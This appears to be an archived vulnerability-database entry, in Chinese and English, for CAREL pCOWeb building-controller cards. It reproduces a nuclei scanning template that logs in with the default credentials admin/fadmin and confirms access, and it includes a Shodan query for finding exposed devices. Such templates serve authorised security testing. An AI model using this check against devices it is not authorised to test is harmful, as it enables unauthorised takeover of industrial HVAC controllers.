---
title: 'pcoweb-default-login: pCOWeb - Default-Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: pCOWeb
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/pcoweb/pcoweb-default-login.yaml
biupoc_url: https://poc.biu.life/ti/sXA0UrTs4t-TXNCI_zuZ1HTmSzlBKSdPrJtyRfUspx97w1dM5K47W7aAyPNN_fgAMmzChP9N6GA2jPXl
references:
- https://www.scribd.com/document/589335464/CAREL-pCOWeb-Default-login-IP-default-username-password
- https://docs.librenms.org/Support/Device-Notes/Carel-pCOweb-Devices/
- https://www.supercontrols.com.ar/wp-content/uploads/2022/06/pCOWeb_manual.pdf
- https://dariusfreamon.wordpress.com/2015/04/25/carel-pcoweb-multiple-default-accounts/
- https://www.redteam-pentesting.de/en/advisories/rt-sa-2019-013/
- https://www.192-168-1-1-ip.co/router/carel/pcoweb/12695/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/pcoweb/pcoweb-default-login.yaml
- https://www.carel.com/documents/10191/0/+050003241/64d78222-c1aa-4b3e-bba6-8175db1db6ad?version=1.2
- https://pentest-tools.com/vulnerabilities-exploits/carel-pcoweb-root-user-default-passwords-telnet_20617
- https://www.aboveair.com/wp-content/uploads/2019/09/BACnet-IP.pdf
---

# pcoweb-default-login: pCOWeb - Default-Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sXA0UrTs4t-TXNCI_zuZ1HTmSzlBKSdPrJtyRfUspx97w1dM5K47W7aAyPNN_fgAMmzChP9N6GA2jPXl) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：pCOWeb
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: pcoweb-default-login

info:
  name: pCOWeb - Default-Login
  author: ritikchaddha
  severity: high
  reference:
    - https://docs.librenms.org/Support/Device-Notes/Carel-pCOweb-Devices/#:~:text=Accessing%20the%20pCOWeb%20card,-Log%20on%20to&text=The%20default%20username%20and%20password%20is%20admin%2Ffadmin%20.
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"pCOWeb"
  tags: pcoweb,default-login,misconfig,vuln

variables:
  username: "admin"
  password: "fadmin"

http:
  - raw:
      - |
        GET /config/pw_left_bar.html HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    host-redirects: true
    max-redirects: 2
    matchers-condition: and
    matchers:
      - type: word
        part: response
        words:
          - "System is using"
          - "pCOWeb"
          - "Configuration"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450221009a56af843261556106123391af1559166bb76a51baae05635bda89f3631969b302203d1acd035c8b1a31251d2594a810c7b18de187327685c33ea26c621e6f570dbe:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pcoweb-default-login-pcoweb-default-login.yaml`](../../pocs/2025/2025_pcoweb-default-login-pcoweb-default-login.yaml)


## 参考链接

- https://www.scribd.com/document/589335464/CAREL-pCOWeb-Default-login-IP-default-username-password
- https://docs.librenms.org/Support/Device-Notes/Carel-pCOweb-Devices/
- https://www.supercontrols.com.ar/wp-content/uploads/2022/06/pCOWeb_manual.pdf
- https://dariusfreamon.wordpress.com/2015/04/25/carel-pcoweb-multiple-default-accounts/
- https://www.redteam-pentesting.de/en/advisories/rt-sa-2019-013/
- https://www.192-168-1-1-ip.co/router/carel/pcoweb/12695/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/pcoweb/pcoweb-default-login.yaml
- https://www.carel.com/documents/10191/0/+050003241/64d78222-c1aa-4b3e-bba6-8175db1db6ad?version=1.2
- https://pentest-tools.com/vulnerabilities-exploits/carel-pcoweb-root-user-default-passwords-telnet_20617
- https://www.aboveair.com/wp-content/uploads/2019/09/BACnet-IP.pdf
